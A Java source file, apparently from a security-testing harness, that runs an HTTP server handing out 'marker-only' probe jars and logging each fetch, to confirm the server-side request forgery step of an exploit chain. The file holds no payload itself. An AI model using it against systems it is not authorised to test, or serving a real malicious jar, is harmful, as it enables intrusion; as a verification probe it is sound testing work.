import com.sun.net.httpserver.HttpServer;
import java.io.*;
import java.net.InetSocketAddress;
import java.nio.file.*;

/** Serves the marker-only probe jar for any path and logs each retrieval, so the
 *  operator can see the target's outbound fetch (the SSRF half of the chain). */
public final class ArtifactServer {
    public static void main(String[] a) throws Exception {
        int port = Integer.parseInt(System.getProperty("port", "8000"));
        final byte[] jar  = Files.readAllBytes(Paths.get("/www/probe"));
        final byte[] jarJ = Files.readAllBytes(Paths.get("/www/probeJ"));
        HttpServer s = HttpServer.create(new InetSocketAddress("0.0.0.0", port), 0);
        s.createContext("/", ex -> {
            byte[] body = ex.getRequestURI().getPath().contains("probeJ") ? jarJ : jar;
            System.out.println("[artifact] " + ex.getRequestMethod() + " " + ex.getRequestURI()
                    + " from " + ex.getRemoteAddress() + " -> serving marker jar (" + body.length + "b)");
            ex.getResponseHeaders().set("Content-Type", "application/java-archive");
            ex.sendResponseHeaders(200, body.length);
            ex.getResponseBody().write(body);
            ex.close();
        });
        s.start();
        System.out.println("[artifact] serving marker-only jar on :" + port);
    }
}
